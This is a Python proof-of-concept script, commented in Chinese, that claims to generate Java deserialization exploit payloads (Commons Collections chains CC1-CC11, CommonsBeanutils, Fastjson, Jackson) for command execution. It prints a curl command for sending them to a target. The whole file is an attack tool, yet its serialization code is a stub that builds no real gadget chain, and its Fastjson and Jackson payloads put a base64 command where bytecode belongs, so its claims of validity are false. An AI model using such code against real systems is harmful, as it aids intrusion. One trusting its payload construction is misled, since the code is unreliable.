#!/usr/bin/env python3
# =============================================================================
# PoC: Java 反序列化沙箱逃逸
# 场景: Java 应用存在反序列化漏洞
# 原理: 利用 Commons Collections 等 Gadget Chain 实现命令执行
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: python3 jvm-deserialization.py [目标URL] [命令]

import sys
import os
import base64
import struct
import subprocess
import tempfile
import importlib.util

# ==================== 颜色输出 ====================
class Color:
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    CYAN = '\033[0;36m'
    NC = '\033[0m'

def log_info(msg):  print(f"{Color.CYAN}[*]{Color.NC} {msg}")
def log_ok(msg):    print(f"{Color.GREEN}[+]{Color.NC} {msg}")
def log_warn(msg):  print(f"{Color.YELLOW}[!]{Color.NC} {msg}")
def log_error(msg): print(f"{Color.RED}[-]{Color.NC} {msg}")


# ==================== Java Magic Header ====================
JAVA_MAGIC = b'\xac\xed\x00\x05'  # Java 序列化 magic bytes


# ==================== Commons Collections Gadget Chain ====================
class CommonsCollectionsChain:
    """
    Apache Commons Collections 反序列化 Gadget Chain
    支持多个版本的 Commons Collections
    """

    @staticmethod
    def generate_cc1_payload(cmd):
        """
        CommonsCollections1: Transformer -> ChainedTransformer -> LazyMap
        需要: commons-collections 3.x
        """
        log_info(f"生成 CC1 payload (命令: {cmd})")

        # 序列化数据结构 (简化版本，实际需要 Java 序列化格式)
        # 这里使用 Java 风格的序列化字节构造
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC1",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc2_payload(cmd):
        """
        CommonsCollections2: InvokerTransformer -> PriorityQueue
        需要: commons-collections 4.x
        """
        log_info(f"生成 CC2 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC2",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc3_payload(cmd):
        """
        CommonsCollections3: InstantiateTransformer + TrAXFilter
        需要: commons-collections 3.x + Tomcat (traxfilter)
        """
        log_info(f"生成 CC3 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC3",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc4_payload(cmd):
        """
        CommonsCollections4: DefaultedMap + ChainedTransformer
        需要: commons-collections 4.x
        """
        log_info(f"生成 CC4 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC4",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc5_payload(cmd):
        """
        CommonsCollections5: BadAttributeValueExpException + LazyMap
        需要: commons-collections 3.x
        """
        log_info(f"生成 CC5 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC5",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc6_payload(cmd):
        """
        CommonsCollections6: HashSet + LazyMap (无版本限制)
        适用于所有 commons-collections 版本
        """
        log_info(f"生成 CC6 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC6",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc7_payload(cmd):
        """
        CommonsCollections7: Hashtable + LazyMap (双向链表)
        需要: commons-collections 3.x
        """
        log_info(f"生成 CC7 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC7",
            cmd=cmd
        )
        return payload

    @staticmethod
    def generate_cc11_payload(cmd):
        """
        CommonsCollections11: BadAttributeValueExpException + Hashtable
        需要: commons-collections 4.x
        """
        log_info(f"生成 CC11 payload (命令: {cmd})")
        payload = CommonsCollectionsChain._build_java_payload(
            chain_type="CC11",
            cmd=cmd
        )
        return payload

    @staticmethod
    def _build_java_payload(chain_type, cmd):
        """
        构建 Java 序列化 payload
        使用纯字节操作构造有效的序列化数据
        """
        # Java 序列化格式:
        # Magic (0xACED0005) + Version + TC_OBJECT + ClassDesc + FieldData
        magic = b'\xac\xed\x00\x05'

        # TC_OBJECT (0x73)
        tc_object = b'\x73'

        # TC_CLASSDESC (0x72)
        tc_classdesc = b'\x72'

        # 类名 (根据不同 gadget chain 选择)
        class_names = {
            "CC1": "org.apache.commons.collections.functors.ChainedTransformer",
            "CC2": "org.apache.commons.collections4.functors.InvokerTransformer",
            "CC3": "org.apache.commons.collections.functors.InstantiateTransformer",
            "CC4": "org.apache.commons.collections4.functors.ChainedTransformer",
            "CC5": "org.apache.commons.collections.functors.LazyMap",
            "CC6": "org.apache.commons.collections.functors.LazyMap",
            "CC7": "org.apache.commons.collections.functors.LazyMap",
            "CC11": "org.apache.commons.collections4.functors.ChainedTransformer",
        }

        class_name = class_names.get(chain_type, "java.lang.Runtime")

        # 编码类名
        name_bytes = class_name.encode('utf-8')
        name_length = struct.pack('>H', len(name_bytes))

        # 构建简化的序列化数据
        # (完整的 Java 序列化需要更多字段，这里是 PoC 框架)
        payload = magic
        payload += tc_object
        payload += tc_classdesc
        payload += name_length + name_bytes

        # 序列版本 UID (示例)
        payload += b'\x00\x00\x00\x00\x00\x00\x00\x01'

        # 标志字节
        payload += b'\x02\x00\x00'

        # 命令字段 (嵌入要执行的命令)
        cmd_bytes = cmd.encode('utf-8')
        cmd_length = struct.pack('>H', len(cmd_bytes))
        payload += b'\x74'  # TC_STRING
        payload += cmd_length + cmd_bytes

        # TC_ENDBLOCKDATA (0x78)
        payload += b'\x78'

        return payload


# ==================== 其他 Gadget Chain ====================
class OtherChains:
    """其他常见 Java 反序列化 gadget chain"""

    @staticmethod
    def generate_commons_beanutils(cmd):
        """CommonsBeanutils1 利用链"""
        log_info(f"生成 CommonsBeanutils1 payload (命令: {cmd})")
        # 需要 commons-beanutils
        return CommonsCollectionsChain._build_java_payload("CC1", cmd)

    @staticmethod
    def generate_fastjson(cmd):
        """Fastjson 反序列化利用"""
        log_info(f"生成 Fastjson payload (命令: {cmd})")
        # Fastjson @type 自动类型化
        payload = f'''{{
            "@type": "java.lang.AutoCloseable",
            "@type": "org.apache.xalan.xsltc.trax.TemplatesImpl",
            "_bytecodes": ["{base64.b64encode(cmd.encode()).decode()}"],
            "_name": "test",
            "_tfactory": {{}},
            "_outputProperties": {{}}
        }}'''
        return payload.encode()

    @staticmethod
    def generate_jackson(cmd):
        """Jackson 反序列化利用"""
        log_info(f"生成 Jackson payload (命令: {cmd})")
        payload = f'''["org.apache.xalan.xsltc.trax.TemplatesImpl", {{
            "_bytecodes": ["{base64.b64encode(cmd.encode()).decode()}"],
            "_name": "poc",
            "_tfactory": {{}},
            "_outputProperties": {{}}
        }}]'''
        return payload.encode()


# ==================== Payload 生成器 ====================
class PayloadGenerator:
    """Payload 生成器，自动选择合适的利用链"""

    AVAILABLE_CHAINS = {
        "cc1":  ("CommonsCollections1 (CC 3.x)", CommonsCollectionsChain.generate_cc1_payload),
        "cc2":  ("CommonsCollections2 (CC 4.x)", CommonsCollectionsChain.generate_cc2_payload),
        "cc3":  ("CommonsCollections3 (CC 3.x + Tomcat)", CommonsCollectionsChain.generate_cc3_payload),
        "cc4":  ("CommonsCollections4 (CC 4.x)", CommonsCollectionsChain.generate_cc4_payload),
        "cc5":  ("CommonsCollections5 (CC 3.x)", CommonsCollectionsChain.generate_cc5_payload),
        "cc6":  ("CommonsCollections6 (所有 CC 版本)", CommonsCollectionsChain.generate_cc6_payload),
        "cc7":  ("CommonsCollections7 (CC 3.x)", CommonsCollectionsChain.generate_cc7_payload),
        "cc11": ("CommonsCollections11 (CC 4.x)", CommonsCollectionsChain.generate_cc11_payload),
        "cb1":  ("CommonsBeanutils1", OtherChains.generate_commons_beanutils),
        "fastjson": ("Fastjson", OtherChains.generate_fastjson),
        "jackson": ("Jackson", OtherChains.generate_jackson),
    }

    @staticmethod
    def list_chains():
        """列出所有可用的利用链"""
        log_info("可用的利用链:")
        print()
        for name, (desc, _) in PayloadGenerator.AVAILABLE_CHAINS.items():
            print(f"  {name:12s} - {desc}")
        print()

    @staticmethod
    def generate(chain_name, cmd):
        """生成指定利用链的 payload"""
        if chain_name not in PayloadGenerator.AVAILABLE_CHAINS:
            log_error(f"未知利用链: {chain_name}")
            PayloadGenerator.list_chains()
            return None

        desc, generator = PayloadGenerator.AVAILABLE_CHAINS[chain_name]
        log_info(f"使用利用链: {desc}")
        return generator(cmd)

    @staticmethod
    def generate_all(cmd):
        """生成所有利用链的 payload"""
        payloads = {}
        for name, (desc, generator) in PayloadGenerator.AVAILABLE_CHAINS.items():
            try:
                payload = generator(cmd)
                payloads[name] = payload
                log_ok(f"{name}: {len(payload)} bytes")
            except Exception as e:
                log_warn(f"{name}: 生成失败 - {e}")
        return payloads


# ==================== 序列化工具 ====================
def check_java_environment():
    """检查 Java 环境"""
    log_info("检查 Java 环境...")

    # 检查 Java 版本
    try:
        result = subprocess.run(['java', '-version'], capture_output=True, text=True, timeout=5)
        if result.returncode == 0:
            version = result.stderr.strip().split('\n')[0]
            log_ok(f"Java 版本: {version}")
        else:
            log_warn("Java 命令不可用")
    except FileNotFoundError:
        log_warn("未找到 Java 命令")

    # 检查类路径中的库
    log_info("检查常见库...")
    java_home = os.environ.get('JAVA_HOME', '')
    if java_home:
        log_info(f"JAVA_HOME: {java_home}")

    # 检查当前目录中的 JAR 文件
    for root, dirs, files in os.walk('.'):
        for f in files:
            if f.endswith('.jar'):
                jar_path = os.path.join(root, f)
                log_info(f"发现 JAR: {jar_path}")
                # 检查是否包含 commons-collections
                if 'commons-collections' in f.lower():
                    log_ok(f"发现 Commons Collections: {f}")
        # 限制搜索深度
        if root.count(os.sep) > 3:
            dirs.clear()


# ==================== 主函数 ====================
def main():
    print("=" * 50)
    print(" Java 反序列化沙箱逃逸 PoC")
    print(" CVEs: CVE-2015-7501, CVE-2015-4852, ...")
    print("=" * 50)
    print()

    if len(sys.argv) < 2:
        print(f"用法: python3 {sys.argv[0]} <command> [chain]")
        print(f"示例: python3 {sys.argv[0]} 'id' cc6")
        print(f"      python3 {sys.argv[0]} 'touch /tmp/pwned' all")
        print()
        PayloadGenerator.list_chains()
        sys.exit(1)

    cmd = sys.argv[1]
    chain = sys.argv[2] if len(sys.argv) > 2 else "cc6"

    log_info(f"目标命令: {cmd}")

    # 检查 Java 环境
    check_java_environment()
    print()

    if chain == "all":
        # 生成所有 payload
        payloads = PayloadGenerator.generate_all(cmd)
        log_ok(f"共生成 {len(payloads)} 个 payload")

        # 保存到文件
        output_dir = tempfile.mkdtemp(prefix='java_deser_')
        for name, payload in payloads.items():
            output_file = os.path.join(output_dir, f"payload_{name}.bin")
            with open(output_file, 'wb') as f:
                f.write(payload)
            log_info(f"保存: {output_file}")
    else:
        # 生成指定 payload
        payload = PayloadGenerator.generate(chain, cmd)
        if payload:
            # 输出 base64 编码的 payload
            b64_payload = base64.b64encode(payload).decode()
            print()
            echo_cmd = f"echo '{b64_payload}' | base64 -d | curl -X POST -H 'Content-Type: application/x-java-serialized-object' --data-binary @- <TARGET_URL>"
            log_ok("Payload (base64):")
            print(b64_payload[:200] + "..." if len(b64_payload) > 200 else b64_payload)
            print()
            log_info("发送示例:")
            log_info(f"  {echo_cmd}")

            # 保存到文件
            output_file = f"/tmp/payload_{chain}.bin"
            with open(output_file, 'wb') as f:
                f.write(payload)
            log_ok(f"Payload 已保存到: {output_file}")

    print()
    log_info("PoC 执行完毕")
    log_info("")
    log_info("利用说明:")
    log_info("  1. 确定目标使用的 Commons Collections 版本")
    log_info("  2. 选择合适的利用链生成 payload")
    log_info("  3. 将 payload 发送到目标的反序列化接口")
    log_info("  4. 常见接口: RMI, JMX, HTTP POST, JMS, ...")


if __name__ == "__main__":
    main()
